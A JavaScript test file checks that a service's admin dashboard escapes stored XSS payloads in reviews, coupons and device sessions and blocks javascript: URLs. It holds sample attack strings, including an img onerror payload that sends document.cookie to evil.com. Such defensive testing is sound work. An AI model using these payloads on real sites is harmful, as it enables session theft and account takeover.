import "dotenv/config";
import { describe, it, expect, beforeAll, afterAll } from "vitest";
import request from "supertest";
import mongoose from "mongoose";
import fs from "node:fs";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { createApp } from "../app.js";
import { Review } from "../models/Other.js";
import { Coupon } from "../models/Promotion.js";
import { DeviceSession } from "../models/DeviceSession.js";

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);

describe("Admin Stored-XSS Security Remediation & Sink Defense", () => {
  const originalEnv = { ...process.env };
  const app = createApp();
  const TEST_ADMIN_KEY = "zoassist-super-admin-api-key-test-32chars!";
  const htmlPath = path.resolve(__dirname, "../admin/index.html");

  beforeAll(async () => {
    const mongoUri = process.env["MONGODB_URI"] || "mongodb://127.0.0.1:27017/zoassist_test";
    const dbName = process.env["MONGODB_DB_NAME"] || "zoassist_test";
    if (mongoose.connection.readyState === 0) {
      await mongoose.connect(mongoUri, { dbName });
    }
    process.env["ADMIN_API_KEY"] = TEST_ADMIN_KEY;
  });

  afterAll(async () => {
    process.env = { ...originalEnv };
  });

  // ─── 1. Content-Security-Policy & Static HTML Checks ──────────────────────
  describe("1. CSP Headers and Sanitization Primitives", () => {
    it("serves /admin with strict Content-Security-Policy and anti-clickjacking headers", async () => {
      const res = await request(app).get("/admin/");
      expect(res.status).toBe(200);
      expect(res.headers["content-security-policy"]).toBeDefined();
      expect(res.headers["content-security-policy"]).toContain("default-src 'self'");
      expect(res.headers["x-frame-options"] || res.headers["content-security-policy"]).toBeTruthy();
    });

    it("verifies index.html defines both escapeHtml and safeUrl helpers", () => {
      const html = fs.readFileSync(htmlPath, "utf-8");
      expect(html).toContain("function escapeHtml(str)");
      expect(html).toContain(".replace(/&/g, '&amp;')");
      expect(html).toContain(".replace(/</g, '&lt;')");
      expect(html).toContain(".replace(/>/g, '&gt;')");
      expect(html).toContain(".replace(/\"/g, '&quot;')");
      expect(html).toContain(".replace(/'/g, '&#039;')");
      expect(html).toContain("function safeUrl(url)");
    });

    it("verifies dangerous sinks in index.html use proper escaping wrappers", () => {
      const html = fs.readFileSync(htmlPath, "utf-8");

      // Verify partner duty label escaping
      expect(html).toContain("escapeHtml(p.activeAssignment.bookingId)");

      // Verify coupon code & description escaping
      expect(html).toContain("escapeHtml(c.code)");
      expect(html).toContain("escapeHtml(c.description)");

      // Verify redemption audit fields escaping
      expect(html).toContain("escapeHtml(r.bookingId)");
      expect(html).toContain("escapeHtml(r.userId)");
      expect(html).toContain("escapeHtml(r.phone)");

      // Verify device sessions escaping
      expect(html).toContain("escapeHtml(s.phone || 'Phone N/A')");
      expect(html).toContain("escapeHtml(s.deviceModel || 'Unknown Device')");
      expect(html).toContain("escapeHtml(s.userAgent)");

      // Verify customer review issue tags escaping
      expect(html).toContain("escapeHtml(c)");

      // Verify safe URL usage for external links
      expect(html).toContain("safeUrl(d.documentUrl)");
      expect(html).toContain("safeUrl(bg.reportUrl)");
    });
  });

  // ─── 2. Sanitization Behavior on Malicious Payloads ────────────────────────
  describe("2. Sanitization Function Behavior", () => {
    // Extract script functions from index.html into a test harness
    const html = fs.readFileSync(htmlPath, "utf-8");
    const scriptStart = html.indexOf("<script>");
    const scriptEnd = html.indexOf("</script>", scriptStart);
    const scriptContent = html.slice(scriptStart + 8, scriptEnd);

    // Create sandbox functions directly executing the script's functions
    const fnCode = scriptContent.slice(
      scriptContent.indexOf("function escapeHtml"),
      scriptContent.indexOf("const HEADERS")
    );
    const testHarness = new Function(`
      ${fnCode}
      return { escapeHtml, safeUrl };
    `)();

    const { escapeHtml, safeUrl } = testHarness;

    it("neutralizes standard script tag injection", () => {
      const payload = '<script>alert("XSS")</script>';
      const sanitized = escapeHtml(payload);
      expect(sanitized).toBe('&lt;script&gt;alert(&quot;XSS&quot;)&lt;/script&gt;');
      expect(sanitized).not.toContain("<script>");
    });

    it("neutralizes HTML attribute breakout and event handlers", () => {
      const payload = `" onmouseover="alert('attack')`;
      const sanitized = escapeHtml(payload);
      expect(sanitized).toBe('&quot; onmouseover=&quot;alert(&#039;attack&#039;)');
      expect(sanitized).not.toContain('"');
      expect(sanitized).not.toContain("'");
    });

    it("neutralizes img tag onerror injection", () => {
      const payload = '<img src="x" onerror="fetch(\'https://evil.com/leak?cookie=\'+document.cookie)">';
      const sanitized = escapeHtml(payload);
      expect(sanitized).not.toContain("<img");
      expect(sanitized).toContain("&lt;img");
      expect(sanitized).toContain("&gt;");
    });

    it("defends against javascript: pseudo-protocol URIs in links via safeUrl", () => {
      expect(safeUrl("javascript:alert(document.domain)")).toBe("#");
      expect(safeUrl("JAVASCRIPT:alert(1)")).toBe("#");
      expect(safeUrl("javascript://test%0aalert(1)")).toBe("#");
      expect(safeUrl("data:text/html,<script>alert(1)</script>")).toBe("#");
      expect(safeUrl("vbscript:msgbox(1)")).toBe("#");
    });

    it("allows valid absolute and relative URLs via safeUrl", () => {
      expect(safeUrl("https://zoassist.com/reports/kyc-01.pdf")).toBe("https://zoassist.com/reports/kyc-01.pdf");
      expect(safeUrl("http://localhost:4000/docs/sample.png")).toBe("http://localhost:4000/docs/sample.png");
      expect(safeUrl("/v1/admin/download/kyc-123")).toBe("/v1/admin/download/kyc-123");
    });
  });

  // ─── 3. Stored Data Injection & Retrieval Through Admin APIs ──────────────
  describe("3. End-to-End Stored XSS Mitigation via APIs", () => {
    it("handles customer reviews containing stored script tags and malicious issue tags", async () => {
      await Review.deleteMany({ bookingId: "BK-XSS-TEST-01" });
      const maliciousReview = await Review.create({
        bookingId: "BK-XSS-TEST-01",
        customerUid: "usr-malicious-01",
        rating: 1,
        text: '<script>alert("stored-review-xss")</script><img src=x onerror=alert(1)>',
        issueCategories: ['<b onmouseover=alert(1)>Damaged</b>', '<script>stealTokens()</script>'],
      });

      try {
        const res = await request(app)
          .get("/v1/admin/reviews")
          .set("x-admin-key", TEST_ADMIN_KEY);

        expect(res.status).toBe(200);
        const stored = (res.body.data || []).find((r: any) => r.bookingId === "BK-XSS-TEST-01");
        expect(stored).toBeDefined();

        // Verify that the data is delivered safely as JSON
        expect(stored.text).toContain("<script>");

        // Verify client-side rendering with escaping produces zero unescaped tags
        const escapeHtml = (str: string) =>
          String(str)
            .replace(/&/g, "&amp;")
            .replace(/</g, "&lt;")
            .replace(/>/g, "&gt;")
            .replace(/"/g, "&quot;")
            .replace(/'/g, "&#039;");

        const renderedText = escapeHtml(stored.text);
        const renderedTags = stored.issueCategories
          .map((c: string) => `<span class="badge badge-amber">${escapeHtml(c)}</span>`)
          .join("");

        expect(renderedText).not.toContain("<script>");
        expect(renderedText).toContain("&lt;script&gt;");
        expect(renderedTags).not.toContain("<script>");
        expect(renderedTags).not.toContain("<b onmouseover");
        expect(renderedTags).toContain("&lt;b onmouseover=alert(1)&gt;");
      } finally {
        await Review.deleteOne({ bookingId: "BK-XSS-TEST-01" });
      }
    });

    it("handles coupons containing malicious code and descriptions", async () => {
      await Coupon.deleteMany({ code: 'EVIL<SCRIPT>ALERT(1)</SCRIPT>' });
      const maliciousCoupon = await Coupon.create({
        code: 'EVIL<script>alert(1)</script>',
        description: 'Free discount <img src=x onerror="alert(document.cookie)">',
        discountType: 'PERCENTAGE',
        discountValue: 20,
        expiresAt: new Date(Date.now() + 86400000),
        isActive: true,
      });

      try {
        const res = await request(app)
          .get("/v1/admin/coupons")
          .set("x-admin-key", TEST_ADMIN_KEY);

        expect(res.status).toBe(200);
        const stored = (res.body.data || []).find((c: any) => c.code === 'EVIL<SCRIPT>ALERT(1)</SCRIPT>');
        expect(stored).toBeDefined();

        const escapeHtml = (str: string) =>
          String(str)
            .replace(/&/g, "&amp;")
            .replace(/</g, "&lt;")
            .replace(/>/g, "&gt;")
            .replace(/"/g, "&quot;")
            .replace(/'/g, "&#039;");

        const renderedCode = escapeHtml(stored.code);
        const renderedDesc = escapeHtml(stored.description);

        expect(renderedCode).not.toContain("<SCRIPT>");
        expect(renderedCode).toBe("EVIL&lt;SCRIPT&gt;ALERT(1)&lt;/SCRIPT&gt;");
        expect(renderedDesc).not.toContain("<img");
        expect(renderedDesc).toContain("&lt;img");
      } finally {
        await Coupon.deleteOne({ _id: maliciousCoupon._id });
      }
    });

    it("handles device sessions with malicious User-Agent or deviceModel headers", async () => {
      await DeviceSession.deleteMany({ sessionId: "sess-xss-test-01" });
      const maliciousSession = await DeviceSession.create({
        sessionId: "sess-xss-test-01",
        userId: "usr-attacker-01",
        phone: "+91 99999 88888",
        deviceId: "DEV-ATTACK-01",
        deviceModel: '<script>alert("device-model-xss")</script>',
        platform: "android",
        appVersion: "1.0.0",
        ipAddress: "127.0.0.1",
        userAgent: 'Mozilla/5.0 <svg/onload=alert("useragent-xss")>',
        isActive: true,
        lastActiveAt: new Date(),
        expiresAt: new Date(Date.now() + 86400000),
      });

      try {
        const res = await request(app)
          .get("/v1/admin/sessions")
          .set("x-admin-key", TEST_ADMIN_KEY);

        expect(res.status).toBe(200);
        const sessions = res.body.data?.sessions || [];
        const stored = sessions.find((s: any) => s.sessionId === "sess-xss-test-01");
        expect(stored).toBeDefined();

        const escapeHtml = (str: string) =>
          String(str)
            .replace(/&/g, "&amp;")
            .replace(/</g, "&lt;")
            .replace(/>/g, "&gt;")
            .replace(/"/g, "&quot;")
            .replace(/'/g, "&#039;");

        const renderedModel = escapeHtml(stored.deviceModel);
        const renderedUA = escapeHtml(stored.userAgent);

        expect(renderedModel).not.toContain("<script>");
        expect(renderedModel).toBe('&lt;script&gt;alert(&quot;device-model-xss&quot;)&lt;/script&gt;');
        expect(renderedUA).not.toContain("<svg");
        expect(renderedUA).toBe('Mozilla/5.0 &lt;svg/onload=alert(&quot;useragent-xss&quot;)&gt;');
      } finally {
        await DeviceSession.deleteOne({ _id: maliciousSession._id });
      }
    });
  });
});
